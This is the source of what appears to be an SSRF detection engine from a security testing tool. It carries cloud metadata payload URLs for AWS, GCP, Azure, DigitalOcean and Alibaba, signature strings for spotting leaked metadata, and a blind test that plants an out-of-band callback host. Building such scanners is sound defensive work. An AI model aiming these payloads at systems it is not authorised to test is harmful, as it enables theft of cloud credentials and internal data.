"""
SSRF (Server-Side Request Forgery) engine.

Two independent, composable detection methods:

  - test_cloud_metadata_fetch: sends a payload pointing at a well-known
    cloud metadata endpoint (AWS/GCP/Azure/DigitalOcean/Alibaba) and checks
    whether the response reflects real metadata content back - proves a
    NON-blind SSRF (the response itself leaks the fetched content).

  - test_blind_ssrf: embeds a unique OOB callback host in the payload and
    waits for an out-of-band interaction (via engines/oob.py) - proves a
    BLIND SSRF, where the response gives no visible signal that the
    backend made the request, so the only proof is the backend's own
    outbound DNS/HTTP call reaching infrastructure this engine controls.

Both take a `build_request` callback rather than hardcoding "put the
payload in query param X" - SSRF payloads land in wildly different places
(a URL query param, a JSON body field, a webhook-callback-URL field, an
image-fetch-by-URL feature, an XML entity, a PDF-generation URL, etc.), so
the caller decides exactly where the payload goes and how the request is
built; this engine only decides what payload to try and how to judge the
result.
"""
from __future__ import annotations

from dataclasses import dataclass, field
from typing import Callable

from engines.oob import OOBSession
from testing.http_client import HttpResult, TesterHttpClient

# (label, url) - metadata endpoints across major clouds. IMDSv1-style
# AWS endpoint only (no token dance) since the point is detecting that the
# backend fetched ANY attacker-chosen URL at all, not emulating a full
# cloud exploitation chain.
CLOUD_METADATA_PAYLOADS = [
    ("aws_imdsv1", "http://169.254.169.254/latest/meta-data/"),
    ("gcp", "http://metadata.google.internal/computeMetadata/v1/"),
    ("azure", "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
    ("digitalocean", "http://169.254.169.254/metadata/v1/"),
    ("alibaba", "http://100.100.100.200/latest/meta-data/"),
]

# Substrings that only appear in a REAL metadata response, not in a
# generic "connection refused" / "could not resolve" error page. Kept
# narrow and label-specific to avoid a generic word like "instance"
# matching unrelated application content.
METADATA_SIGNATURES = {
    "aws_imdsv1": ("ami-id", "instance-id", "hostname", "iam/"),
    "gcp": ("computemetadata", "instance/service-accounts"),
    "azure": ("\"compute\":", "subscriptionid", "vmid"),
    "digitalocean": ("droplet_id", "\"region\":"),
    "alibaba": ("instance-id", "region-id"),
}


@dataclass
class SsrfFinding:
    technique: str  # "cloud_metadata" | "blind_oob"
    verdict: str  # "likely_vulnerable" | "likely_safe" | "inconclusive"
    payload: str
    reasons: list = field(default_factory=list)
    result: HttpResult | None = None
    matched_label: str | None = None


def test_cloud_metadata_fetch(
    client: TesterHttpClient,
    build_request: Callable[[str], tuple],
    technique_tags: set,
    payloads: list = None,
) -> list:
    """Tries each (label, url) cloud-metadata payload. `build_request(payload)`
    must return (method, url, headers, body) with `payload` embedded wherever
    the caller's target parameter actually lives, already fully formed and
    ready to pass straight to client.request(method, url, ..., headers=,
    body=). Returns one SsrfFinding per payload tried."""
    findings = []
    for label, payload_url in payloads or CLOUD_METADATA_PAYLOADS:
        method, url, headers, body = build_request(payload_url)
        result = client.request(
            method, url, technique_tags, headers=headers, body=body,
            note=f"SSRF cloud metadata test: {label} ({payload_url})",
        )
        body_lower = result.body.decode(errors="replace").lower()
        signatures = METADATA_SIGNATURES.get(label, ())
        matched = [sig for sig in signatures if sig in body_lower]

        if matched:
            verdict = "likely_vulnerable"
            reasons = [
                f"response contains {label} metadata signature(s) {matched} "
                f"after requesting a fetch of {payload_url!r} - the backend "
                f"actually reached cloud metadata infrastructure and "
                f"reflected its content back"
            ]
        elif result.status in (200, 201) and len(result.body) > 0:
            verdict = "inconclusive"
            reasons = [
                f"request succeeded (status {result.status}) but no known "
                f"{label} metadata signature was found in the response - "
                f"could be a different metadata format, a generic success "
                f"page unrelated to the fetch, or the fetch failed silently; "
                f"review the response body manually"
            ]
        else:
            verdict = "likely_safe"
            reasons = [f"status {result.status}, no metadata signature - fetch likely blocked/failed"]

        findings.append(
            SsrfFinding(
                technique="cloud_metadata", verdict=verdict, payload=payload_url,
                reasons=reasons, result=result, matched_label=label if matched else None,
            )
        )
    return findings


def test_blind_ssrf(
    client: TesterHttpClient,
    oob: OOBSession,
    build_request: Callable[[str], tuple],
    technique_tags: set,
    scheme: str = "http",
    wait_timeout: float = 15.0,
) -> SsrfFinding:
    """Embeds a fresh OOB host as the payload URL, sends the request, then
    waits for an out-of-band interaction. technique_tags must include both
    SSRF_TESTING and whatever OOBSession already requires (OUT_OF_BAND_TESTING
    + THIRD_PARTY_SERVICE_TESTING) - not re-validated here since OOBSession's
    own construction already enforced it; this function just uses an
    already-constructed, already-authorized session.
    """
    host = oob.get_host()
    payload_url = f"{scheme}://{host}/ssrf-probe"
    method, url, headers, body = build_request(payload_url)

    result = client.request(
        method, url, technique_tags, headers=headers, body=body,
        note=f"Blind SSRF test via OOB callback: {payload_url}",
    )

    interaction = oob.wait_for_interaction(host, timeout=wait_timeout)
    if interaction:
        verdict = "likely_vulnerable"
        reasons = [
            f"the backend made an out-of-band {interaction.protocol} request "
            f"to {host}, a domain generated for this specific test and never "
            f"shared anywhere else - this is unambiguous proof the backend "
            f"fetched an attacker-controlled URL, even though the HTTP "
            f"response itself (status {result.status}) gave no visible signal"
        ]
    else:
        verdict = "inconclusive"
        reasons = [
            f"no out-of-band interaction arrived within {wait_timeout}s - "
            f"either the backend didn't fetch the URL, outbound network "
            f"egress to the public internet is blocked from the backend "
            f"(common in hardened/internal environments), or the request "
            f"needs more time; this does NOT prove the endpoint is safe, "
            f"only that this specific test didn't catch it"
        ]

    return SsrfFinding(
        technique="blind_oob", verdict=verdict, payload=payload_url,
        reasons=reasons, result=result,
    )
